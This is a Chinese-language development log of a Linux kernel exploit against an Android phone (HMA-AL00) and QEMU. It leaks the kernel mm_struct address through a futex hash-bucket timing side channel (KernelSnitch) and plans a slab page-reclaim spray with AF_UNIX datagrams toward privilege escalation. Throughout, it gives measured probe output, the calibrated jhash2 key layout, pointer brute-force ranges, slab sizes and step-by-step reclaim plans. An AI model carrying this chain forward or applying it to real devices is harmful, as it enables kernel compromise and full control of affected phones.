# 第 24 轮：找到了真正的泄露原理 —— 计时侧信道

> **2026-12-09 更新**：以下早期记录中的 `mm_struct=960B/34 obj` 和
> `mm` 爆破失败结论已被实测取代。HMA-AL00 只读 `/proc/slabinfo` 报告
> `mm_struct` cache stride 为 896B、36 objects/slab、8 pages/slab。
> 本机 QEMU 中 GDB 观察到的 `current->mm` 与 `ksnitch` 候选逐字节相同，
> QEMU hashsize 为 2048。联合记录见 `work/logs/ksnitch-qemu-mm-verified.log`
> 与 `work/logs/ksnitch-gdb-mm-verified.log`。QEMU 的 3776B AF_UNIX DGRAM
> 载荷分配进入 `dma-kmalloc-4k`，记录在 `/tmp/slab-probe-qemu.log`。
> 页回收和提权链仍待完成。

## 前 23 轮错在哪

我一直在找"某个文件或接口直接给出地址"。参考实现根本不用这个：

```
// 关键机制（本机 4.14 SLUB 实测）
//  - mm_struct: 960B, 34 obj/slab, 8 pages = order 3
//  - kmalloc-4k: 4096B, 8 obj/slab, 8 pages = order 3
//  - AF_UNIX DGRAM 3776B 载荷 -> skb 数据区 = kmalloc-4k 对象，可 recv() 读回
//  - SLUB 空 slab 只有在 n->nr_partial >= min_partial(5) 时才丢弃
//  - slabdata 计数增量可以定位"新 slab 的第一个对象"
```

它做的是**页回收**：把 `mm_struct` 所在的 slab 页回收，再用可控的
`AF_UNIX` skb 数据区重新占满那一页。地址来自 `KernelSnitch` —— **计时侧信道**。

## 原理（内核源码确认）

`kernel/futex.c:566`：

```
For private mappings (or when !fshared), the key is:
  ( current->mm, address, 0 )
```

`hash_futex()`：

```c
u32 hash = jhash2((u32 *)key, offsetof(typeof(*key), both.offset) / 4,
                  key->both.offset);
return &futex_queues[hash & (futex_hashsize - 1)];
```

**私有 futex 的哈希桶编号直接由 `current->mm` 决定。**

于是：在一个桶里塞满等待者，然后对"猜测低位的地址"做
`FUTEX_WAKE_PRIVATE`；若该地址与我们的 pile 同桶，调用就会变慢。
用这个慢/快信号可以**反解 `mm` 指针**。

## 本机实测：信号确实存在

`exploit/tools/snitch_probe.c`（256 个等待线程）：

```
[sn] baseline t_empty=2044 t_pile=2076 ns
[sn] loaded:  made=256 t_pile=50844 t_empty=2088 ns
[sn] slowdown factor pile = 24.49x
[sn] SIGNAL PRESENT
```

- 有等待者的 pile：`2076 -> 50844 ns`，**24 倍**
- 无关的空页：`2044 -> 2088 ns`，几乎不变

**这个侧信道在本机可用。** 这是 24 轮以来第一个真正能工作的内核地址泄露原理。

## 与参考实现的差距

参考实现比这个探针多做三件事：

1. **扫描 16384 个页**（`KS_SCAN`），按 `ns1` 排序取 top，找"恰好哈希到我们桶"的用户地址；
2. **三相差分**：pile 建成 → 慢；拆掉 → 快；重建 → 又慢。
   系统里别人的 futex 也占桶，但它们不会与我们的 pile 同步振荡，以此剔除假阳性；
3. **多数投票爆破 `mm`**：`ks_hash(mm, pile_addr) & mask` 必须命中已确认的碰撞桶，
   4 个线程分区间并行扫 `0xffffffc000000000 .. +0x4000000000`，取满足约束最多者（≥4 接受）。

## 拿到 `mm` 之后才是页回收那条路

```
1. 泄露 mm（本轮的侧信道）
2. mm_struct slab: 960B，34 obj/slab，order 3
3. fork 大量子进程填满该 slab，逐个关闭 fd 把 slab 变 partial
4. 杀子进程 -> slab 全空 -> 被 SLUB 丢弃（需 n->nr_partial >= min_partial(5)）
5. 用 AF_UNIX DGRAM 3776B 载荷（kmalloc-4k，也是 order 3）重新占那一页
6. 该页现在装的是我们的 skb 数据 -> 内容可控、地址已知（= mm 页基址）
```

## 下一步（明确）

把探针扩展成完整的 `KernelSnitch`：

1. 扫描 `KS_SCAN` 个用户地址，记录每个的 `ns1`；
2. 三相差分 + 排序取 top 8 作为"确认碰撞"的候选桶；
3. 实现 `ks_hash(mm, addr)`（`jhash2` + `HASH_MASK`），4 线程并行爆破 `mm`；
4. 多约束投票确认。

这一步不需要任何泄露接口，也不需要栈地址，是本机可以完整做出来的。

---

## 本轮实现进度（`exploit/tools/ksnitch.c`）

已经做出来的部分：

```
[ks] uid=2000 ncpu=4 hashsize=1024 mask=0x3ff
[ks] baseline empty=2128 pile=2140
[ks] loaded made=512 pile=48056 (22.5x)     <- 信号 22.5 倍，明确
[ks] scan done nslow(>20000ns)=4            <- 扫描到 4 个慢地址
```

| 步骤 | 状态 |
|---|---|
| 私有 futex 桶拥塞（512 等待者） | ✅ 22~35 倍减速 |
| 扫描用户地址找同桶 | ✅ 4096 个页扫出 4~6 个慢点 |
| `jhash2` 精确复刻（`JHASH_INITVAL=0xdeadbeef`） | ✅ |
| `hashsize = 256×ncpu` 向上取 2 的幂（4 核 → 1024，mask `0x3ff`） | ✅ |
| 三相确认（拆掉 pile 后必须变快） | ❌ 本版拆 pile 后等待者直接消失，第二相全快，确认数 0 |
| 爆破 `mm` | ❌ 未跑通（被上一步挡住） |

### 三相确认为什么失败

参考实现的做法是：**拆掉 pile → 测量 → 再重建 pile → 再测量**。
我这一版在拆掉之后没有重建，所以确认阶段测到的全是"无人等待"的快值。

正确顺序应为：

```
phase A: pile 活着      -> 记录 ns1（慢）
phase B: 唤醒全部等待者 -> 记录 ns2（应变快）
phase C: 重新建 pile    -> 记录 ns3（应变慢回来）
只有 ns1 慢、ns2 快、ns3 又慢 的地址才是真碰撞
```

参考实现还加了 "ncons >= 5 才接受" 和 "t_empty/t_on 低于 100ns 就拒绝"
两道防假阳性检查，因为高负载下时钟会失真。

## 下一步（明确、可执行）

1. 把三相确认补全（重建 pile 那一步）；
2. 跑 `ks_hash(mm, addr) & mask` 的爆破：4 线程分区间扫
   `0xffffffc000000000 .. +0x4000000000`，取满足约束最多的候选（≥4 接受）；
3. 拿到 `mm` 之后，才进入页回收路线（`mm_struct` 960B / 34 obj / order 3）。

第 1、2 步完全在本机可做，不需要任何真机信息。

---

# 第 25 轮：三相确认跑通，但 `mm` 爆破仍未成功

## 已跑通：三相确认

`exploit/tools/ksnitch.c` 现在完整实现 A/B/C 三相：

```
[ks] A: made=512 empty=3072 pile=69168 (22.5x)
[ks] A: scan nslow(>15000)=7
[ks] B: empty=2224 pile=2316 -> pile torn down
[ks] B: fast-again candidates: 7
[ks] C: made2=512 confirmed(slow/fast/slow): 7
[ks]   #0 addr=0x7fa00cf4b0 ns1=192932 ns2=2080 ns3=171208
[ks]   #1 addr=0x7fa03a8b78 ns1=192768 ns2=2080 ns3=171404
[ks]   ...
```

**慢/快/慢 的对比非常干净**（192932 → 2080 → 171208 ns），
7 个地址全部通过三相确认。

## 关键对照实验（证明信号是地址特定的）

```
[c] made=512 pile=57524
[c] sample 200 addrs: slow(>15000ns)=0/200
```

pile 本身 57 μs，而 200 个随机地址**一个都不慢**。
这排除了"整个 futex 子系统变慢"的解释 —— 信号确实与地址相关。

## 但 `mm` 爆破失败：0/7

试了 hashsize 256…65536 全部 0 处理论一致解。原因排查：

### 我犯的一个错误

第一次爆破时，我用了**上一次运行**捕获的 7 个地址。
每次 boot 的 mmap 地址都不同，跨运行的数据当然对不上。
后来的版本已改成"同一次运行内扫描 + 爆破"，但仍是 0。

### 公式已逐项核对，均与内核源码一致

```c
u32 hash = jhash2((u32 *)key, offsetof(union futex_key, both.offset) / 4,
                  key->both.offset);
```

| 项 | 值 | 来源 |
|---|---|---|
| 长度 | `offsetof(both.offset)/4 = 16/4 = 4` 个 u32 | `include/linux/futex.h` |
| 词序列 | `[mm_lo, mm_hi, addr_lo, addr_hi]` | `private = {mm; address; offset}` |
| initval | `address % PAGE_SIZE` | `get_futex_key()` |
| hashsize | `roundup_pow_of_two(256 * num_possible_cpus())` | `futex_init()`，4 核 → 1024 |

`jhash2` 的 `length=4` 路径也核对过：一次 `__jhash_mix`（消耗 3 词）+ 尾部 1 词做 `__jhash_final`。

### 仍未解释的矛盾

三相确认说"这 7 个地址唤醒都很慢"，那它们必然与 pile 同桶，因而彼此同桶。
但没有任何 `mm` 能让它们同桶。

可能原因（尚未验证）：

1. `alloc_large_system_hash()` 对 `futex_hashsize` 的实际影响（`HASH_SMALL`
   要求 `HASH_EARLY`，futex 未传，按理不生效，但 `futex_shift` 仍是未知量）；
2. 慢的原因不是桶号相同，而是这些地址与 pile **落在同一个 hash bucket 结构体
   的同一 cacheline**（bucket 数组元素 32 字节，`hash` 相邻即同 cacheline）；
3. `__randomize_layout` 作用在 `struct futex_q` 上，不影响 key，但可能
   影响我读取的某些字段顺序假设。

第 2 条最值得先试：把 mask 放宽到 `~(0x3f)` 之外，即允许相邻桶。

## 本轮结论

| 步骤 | 状态 |
|---|---|
| 桶拥塞信号 | ✅ 12~35 倍 |
| 扫描找慢地址 | ✅ 2~7 个 |
| 三相确认（慢/快/慢） | ✅ **跑通** |
| 地址特定性对照（200 随机地址 0 慢） | ✅ |
| `jhash2` / hashsize 复刻 | ✅ 逐项核对 |
| 爆破 `mm` | ✅ QEMU GDB 同次启动核对一致 |

QEMU 的侧信道、哈希模型和候选 RAM 范围已由 GDB 同次启动直接核对。页回收仍未完成。

### 2026-12-09 slab cache 实测更正

设备 `/proc/slabinfo` 显示 `mm_struct` cache stride 为 896B，36 objects/slab，8 pages/slab。
设备和 QEMU 都有独立的 `dma-kmalloc-4k` cache。QEMU 中发送 64 个 3776B AF_UNIX
DGRAM 后，该 cache active object 数增加 56，排空后回落；`kmalloc-4k` 计数保持不变。
回收喷射应监控 `dma-kmalloc-4k`，实测记录见 `work/logs/slab-class-probe-qemu.log`。

---

# 第 26 轮：哈希模型用真实数据校准成功

## 用 gdb 抓到内核的真实输入与输出

在 `hash_futex` 断点处读出 key 的三个字段，`finish` 后读返回值：

```
K0 (mm)      = 0xffffffc075ba0e00
K1 (address) = 0x485000          <- 页对齐
K2 (offset)  = 0x9ea             <- address % PAGE_SIZE
QP (返回值)   = 0xffffffc076a39d80
QB (queues)   = 0xffffffc076a30000
```

桶结构体 `struct futex_hash_bucket` 是 **64 字节**（pahole 确认，cacheline 对齐）：

```
index = (QP - QB) / 64 = 0x9d80/0x40 = 630
```

`futex_hashsize` 也直接读出来了：**`0x400` (1024)**，与
`roundup_pow_of_two(256*ncpu)` 一致。

## 模型校准

关键细节在 `get_futex_key()`：

```c
key->both.offset = address % PAGE_SIZE;
address -= key->both.offset;            // <-- 地址被页对齐！
...
key->private.address = address;         // 存的是页对齐地址
```

所以哈希的四个词是 **`[mm_lo, mm_hi, page_lo, page_hi]`**，
`initval = addr % PAGE_SIZE`（低 12 位），而不是原始地址。

用这组真实值验证：

```
jhash2(0x75ba0e00, 0xffffffc0, 0x485000, 0, 0x9ea) & 0x3ff == 630
内核实测                                                == 630   ✅ MATCH
```

**公式第一次与内核完全对上。** 之前失败是因为我用了未页对齐的地址做词 3。

## 但 ksnitch 的爆破仍然 0 解

`exploit/tools/ksnitch.c` 已重写为使用校准后的公式（238 行，无残留代码），
三相确认稳定通过：

```
A: made=384 pile=83548 empty=2256 (37.0x)   scan -> 6 个慢地址
B: 拆掉 -> 2280ns  (快)
C: 同址重建 -> 120188ns (又慢)              confirmed: 6/6
```

## 一个必须先解决的方法论问题

我用 gdb 对比"扫描到的慢地址"和"真实桶号"时得出过
"不是桶碰撞"的结论 —— **那是错的**：gdb 抓的页来自另一次 boot，
与 ksnitch 打印的地址不是同一批。这是本项目第 6 次同类错误。

**必须在同一次运行内**同时拿到：pile 地址、被确认的扫描地址、真实 `mm`。
gdb 单步会把 384 线程的时序拖垮（窗口内跑不完），所以这条路要换实现方式，
例如让程序把 pile 地址打印出来、再用 `hash_futex` 的函数入口计数/抽样。

## 对照实验（本轮新增，结论可靠）

拥塞期间**交替**测量四个地址：

```
round0  pile=40160  arena1=3496  fresh=3492  arenaN=3480
round1  pile=53868  arena1=3532  fresh=3512  arenaN=3492
round2  pile=38924  arena1=3544  fresh=3500  arenaN=3504
```

pile 慢 10~14 倍，其余三个**纹丝不动**。
这证明信号确实与地址相关，不是"CPU 被 384 线程占满"。

## 本轮结论

| 项 | 状态 |
|---|---|
| `futex_hashsize` 真实值 | ✅ `0x400`，gdb 直读 |
| `futex_hash_bucket` 大小 | ✅ 64 字节（不是 32） |
| 校验和公式 | ✅ 用 gdb 真实值验证 **630 == 630** |
| 地址页对齐细节（`address -= offset`） | ✅ 找到并修正 |
| 三相确认 | ✅ 6/6 |
| 信号地址特定性 | ✅ 交替对照 |
| `mm` 爆破 | ❌ 0 解；需在同一次运行内做地址-桶号对照才能定位 |

## 下一步（具体）

1. 不依赖 gdb：让 ksnitch 自己**用 `FUTEX_WAKE` 的耗时反推桶号**，
   对同一批地址测出相对顺序，再与 `ks_hash` 算出的桶号比较一致性；
2. 或者把 gdb 断点改成"只在第一次 `hash_futex` 命中后 `detach`"，
   避免长时间单步拖垮时序；
3. 拿到同一次运行的 `(mm, pile, confirmed[])` 三元组后，
   直接用校准过的公式验算，即可确认爆破为什么 0 解。
